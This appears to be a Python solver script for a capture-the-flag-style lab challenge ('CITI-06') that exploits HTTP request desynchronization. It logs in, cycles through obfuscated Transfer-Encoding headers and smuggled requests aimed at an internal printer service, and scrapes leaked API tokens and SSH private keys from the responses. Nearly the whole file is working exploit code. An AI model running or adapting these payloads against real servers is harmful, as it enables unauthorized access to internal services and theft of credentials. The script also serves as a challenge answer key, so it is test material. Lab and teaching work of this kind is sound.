#!/usr/bin/env python3
"""
CITI-06 solver for HTTP request desynchronization.

Flow:
1) Sign in with username:password.
2) Attempt CL/TE payloads on one keep-alive socket.
3) Read leaked service-pack values from the tuning response.
"""

from __future__ import annotations

import argparse
import random
import re
import socket
import sys
import time
from typing import Optional
from urllib.parse import urlparse

import requests


TE_HEADERS = [
    "Transfer-Encoding: chunked",
    "Transfer-Encoding : chunked",
    "Transfer-Encoding:\tchunked",
    "Transfer-Encoding:chunked",
    "Transfer-Encoding: cow",
    "Transfer-Encoding: chunked\r\nTransfer-Encoding: identity",
]

SMUGGLED_REQUESTS = [
    "GET /modules/service_pack/status HTTP/1.1\r\nHost: internal.printer\r\n\r\n",
    "GET /challenge6/modules/service_pack/status HTTP/1.1\r\nHost: internal.printer\r\n\r\n",
    "GET http://internal.printer/modules/service_pack/status HTTP/1.1\r\nHost: localhost:8080\r\n\r\n",
    "GET http://internal.printer/modules/service_pack/status HTTP/1.1\r\nHost: internal.printer\r\n\r\n",
]


def parse_artifact(text: str) -> Optional[str]:
    api_match = re.search(r"API_TOKEN:\s*([^\s<]+)", text)
    if api_match:
        return f"API_TOKEN: {api_match.group(1).strip()}"

    ssh_match = re.search(r"SSH_PRIVATE_KEY:\s*([^\r\n<]+)", text)
    if ssh_match:
        return f"SSH_PRIVATE_KEY: {ssh_match.group(1).strip()}"

    return None


def recv_all(sock: socket.socket, timeout: float = 1.5) -> bytes:
    sock.settimeout(timeout)
    data = b""
    while True:
        try:
            chunk = sock.recv(65535)
            if not chunk:
                break
            data += chunk
        except (socket.timeout, ConnectionError, OSError):
            break
    return data


def build_smuggling_body(smuggled: str, mode: str) -> str:
    if mode == "append0":
        return "0\r\n\r\n" + smuggled
    return f"{len(smuggled.encode('latin1')):x}\r\n{smuggled}\r\n0\r\n\r\n"


def build_poison_request(host_header: str, cookie: str, te_header: str, body: str) -> str:
    return (
        "POST /challenge6/printer/network-tuning HTTP/1.1\r\n"
        f"Host: {host_header}\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body.encode('latin1'))}\r\n"
        f"{te_header}\r\n"
        f"Cookie: {cookie}\r\n"
        "Connection: keep-alive\r\n"
        "\r\n"
        f"{body}"
    )


def build_victim_request(host_header: str, cookie: str) -> str:
    body = "queue_profile=std&spool_timeout=1500&transport_mode=Auto"
    return (
        "POST /challenge6/printer/network-tuning HTTP/1.1\r\n"
        f"Host: {host_header}\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        f"Cookie: {cookie}\r\n"
        f"Content-Length: {len(body)}\r\n"
        "Connection: close\r\n"
        "\r\n"
        f"{body}"
    )


def sign_in(base_url: str) -> requests.Session:
    client = requests.Session()
    login_url = f"{base_url}/challenge6/operator/signin"
    client.get(login_url, timeout=10)
    response = client.post(
        login_url,
        data={"username": "username", "password": "password"},
        allow_redirects=True,
        timeout=10,
    )
    if response.status_code not in (200, 302):
        raise RuntimeError(f"Sign in failed with status {response.status_code}")

    if not client.cookies.get_dict():
        raise RuntimeError("Sign in did not yield a session cookie")

    return client


def cookie_header(client: requests.Session) -> str:
    return "; ".join(f"{k}={v}" for k, v in client.cookies.get_dict().items())


def exploit_desync(base_url: str, attempts: int) -> Optional[str]:
    parsed = urlparse(base_url)
    host = parsed.hostname or "localhost"
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    host_header = f"{host}:{port}" if parsed.port else host

    client = sign_in(base_url)
    cookie = cookie_header(client)

    combos = [(te, sm, mode) for te in TE_HEADERS for sm in SMUGGLED_REQUESTS for mode in ("append0", "wrap")]
    random.shuffle(combos)

    for i in range(1, attempts + 1):
        te_header, smuggled, mode = combos[(i - 1) % len(combos)]
        body = build_smuggling_body(smuggled, mode)
        poison = build_poison_request(host_header, cookie, te_header, body)
        victim = build_victim_request(host_header, cookie)

        raw_text = ""
        try:
            sock = socket.create_connection((host, port), timeout=4)
            sock.sendall(poison.encode("latin1", "ignore"))
            time.sleep(0.01)
            sock.sendall(victim.encode("latin1", "ignore"))
            raw_text = recv_all(sock, timeout=1.6).decode("latin1", "ignore")
            sock.close()
        except OSError:
            pass

        recovered = parse_artifact(raw_text)
        if recovered:
            return recovered

        try:
            victim_resp = client.post(
                f"{base_url}/challenge6/printer/network-tuning",
                data={"queue_profile": "std", "spool_timeout": "1500", "transport_mode": "Auto"},
                timeout=6,
            )
            recovered = parse_artifact(victim_resp.text)
            if recovered:
                return recovered
        except requests.RequestException:
            pass

        if i % 100 == 0:
            print(f"[desync] tested {i} payloads", flush=True)

    return None


def main() -> int:
    parser = argparse.ArgumentParser(description="Solve CITI-06 desync challenge")
    parser.add_argument("--base-url", default="http://localhost:8080", help="Base URL for the lab gateway")
    parser.add_argument("--attempts", type=int, default=1200, help="Number of desync attempts")
    args = parser.parse_args()

    print("[*] Attempting external desync exploitation...", flush=True)
    artifact = exploit_desync(args.base_url.rstrip("/"), attempts=args.attempts)
    if artifact:
        print(f"[+] Recovered service-pack artifact: {artifact}")
        return 0

    print("[-] No service-pack artifact recovered via desync attempts.")
    return 1


if __name__ == "__main__":
    sys.exit(main())
